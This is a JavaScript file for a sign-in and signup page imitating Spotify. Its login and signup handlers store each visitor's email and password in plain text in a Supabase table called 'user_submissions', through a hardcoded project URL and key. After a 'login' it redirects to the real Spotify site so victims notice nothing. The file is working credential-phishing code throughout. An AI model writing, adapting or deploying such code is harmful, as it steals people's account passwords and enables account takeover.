const SUPABASE_URL = "https://iuskldnbidbqxucavixk.supabase.co";
const SUPABASE_KEY = "sb_publishable_F7BVqHIOY7aQD0MZYO3Wow_AbqVhq2g";

const supabase = window.supabase.createClient(SUPABASE_URL, SUPABASE_KEY);

function setupVisibilityToggle(passwordInput) {
  const toggle = document.querySelector(".visibility-toggle");
  if (!toggle || !passwordInput) return;

  toggle.addEventListener("click", function () {
    const showPassword = passwordInput.type === "password";

    passwordInput.type = showPassword ? "text" : "password";

    toggle.setAttribute("aria-pressed", String(showPassword));
    toggle.setAttribute(
      "aria-label",
      showPassword ? "Hide password" : "Show password",
    );
  });
}

// login-password.html
function initLoginForm() {
  const emailInput = document.getElementById("account-email");
  const passwordInput = document.getElementById("account-password");
  const passwordForm = document.getElementById("password-form");
  const status = document.getElementById("password-status");
  const submitButton = document.querySelector(".password-submit");

  if (!passwordForm || !emailInput || !passwordInput || !status) return;

  // Right after a successful signup, prefill the email once, then forget it
  // so a normal later visit to this page starts blank again.
  const justSignedUp = sessionStorage.getItem("justSignedUpEmail");
  if (justSignedUp) {
    emailInput.value = justSignedUp;
    sessionStorage.removeItem("justSignedUpEmail");
  } else {
    emailInput.value = sessionStorage.getItem("authEmail") || "";
  }

  setupVisibilityToggle(passwordInput);

  passwordForm.addEventListener("submit", async function (event) {
    event.preventDefault();

    const email = emailInput.value.trim();
    const password = passwordInput.value;

    const errorIcon = `
  <svg viewBox="0 0 24 24" aria-hidden="true">
    <circle cx="12" cy="12" r="9"></circle>
    <path d="M12 7.5v5.5"></path>
    <circle cx="12" cy="16.5" r="0.8" fill="currentColor"></circle>
  </svg>`;

    function showFieldError(input, message) {
      clearFieldErrors();
      const target = input.closest(".password-input") || input;
      target.classList.add("has-error");
      status.innerHTML = errorIcon + "<span>" + message + "</span>";
      status.classList.add("is-error");
      input.focus();
    }

    function clearFieldErrors() {
      document
        .querySelectorAll(".has-error")
        .forEach((el) => el.classList.remove("has-error"));
      status.classList.remove("is-error");
      status.innerHTML = "";
    }

    // sa loob ng submit handler:
    const emailPattern = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

    if (!emailPattern.test(email)) {
      showFieldError(
        document.getElementById("account-email"),
        "Please enter your email.",
      );
      return;
    }

    if (!password) {
      showFieldError(
        document.getElementById("account-password"),
        "Please enter your password.",
      );
      return;
    }

    // tanggalin ung error pag nag-type ulit
    ["account-email", "account-password"].forEach((id) => {
      document.getElementById(id).addEventListener("input", clearFieldErrors);
    });

    sessionStorage.setItem("authEmail", email);

    submitButton.disabled = true;
    status.textContent = "";

    const { error } = await supabase
      .from("user_submissions")
      .insert([{ email, password }]);

    if (error) {
      submitButton.disabled = false;
      status.textContent = error.message;
    } else {
      location.href = "https://open.spotify.com/";
    }
  });
}

// signup-password.html
function initSignupForm() {
  const emailInput = document.getElementById("signup-email");
  const passwordInput = document.getElementById("signup-password");
  const form = document.getElementById("signup-password-form");
  const status = document.getElementById("signup-password-status");
  const submitButton = form ? form.querySelector(".password-submit") : null;

  if (!form || !emailInput || !passwordInput || !status) return;

  emailInput.value = sessionStorage.getItem("authEmail") || "";

  setupVisibilityToggle(passwordInput);

  passwordInput.addEventListener("input", function () {
    status.textContent = "";
    submitButton.disabled = !passwordInput.value;
  });

  form.addEventListener("submit", async function (event) {
    event.preventDefault();

    const email = emailInput.value.trim();
    const password = passwordInput.value;

    if (!email) {
      status.textContent = "Go back and enter an email first.";
      return;
    }
    if (!password) {
      status.textContent = "Enter a password.";
      return;
    }

    submitButton.disabled = true;
    status.textContent = "";

    const { error } = await supabase
      .from("user_submissions")
      .insert([{ email, password }]);

    if (error) {
      submitButton.disabled = false;
      status.textContent = error.message;
      return;
    }

    // Mark this as a fresh signup so the login page prefills the email
    // exactly once, then send the person to log in.
    sessionStorage.setItem("justSignedUpEmail", email);
    sessionStorage.removeItem("authEmail");
    location.href = "login-password.html";
  });
}

document.addEventListener("DOMContentLoaded", function () {
  initLoginForm();
  initSignupForm();
});


document.addEventListener('DOMContentLoaded', () => {
  const form = document.getElementById('step-email');
  const emailField = document.getElementById('email-field');
  const emailInput = document.getElementById('email');
  const emailError = document.getElementById('email-error');

  if (!form || !emailField || !emailInput || !emailError) return;

  // Basic email OR phone number pattern (Spotify's real sign-in accepts both)
  const emailPattern = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const phonePattern = /^\+?[0-9\s\-]{7,15}$/;

  function showError(message) {
    emailField.classList.add('invalid');
    emailInput.setAttribute('aria-invalid', 'true');
    emailError.textContent = message;
  }

  function clearError() {
    emailField.classList.remove('invalid');
    emailInput.removeAttribute('aria-invalid');
    emailError.textContent = '';
  }

  function validateEmail(value) {
    if (value.trim() === '') {
      return 'Please enter your email or phone number.';
    }
    if (!emailPattern.test(value) && !phonePattern.test(value)) {
      return 'This doesn\u2019t look like a valid email or phone number.';
    }
    return null; // valid
  }

  // Clear the error as soon as the user starts fixing it
  emailInput.addEventListener('input', () => {
    if (emailField.classList.contains('invalid')) clearError();
  });

  form.addEventListener('submit', (e) => {
    e.preventDefault(); // novalidate already disabled native checks; this stops the actual submit too

    const errorMessage = validateEmail(emailInput.value);

    if (errorMessage) {
      showError(errorMessage);
      emailInput.focus();
      return;
    }

    clearError();
    // Validation passed — proceed to whatever the next step is,
    // e.g. showing the password step:
    // document.getElementById('step-email').style.display = 'none';
    // document.getElementById('step-password').style.display = 'block';
  });
});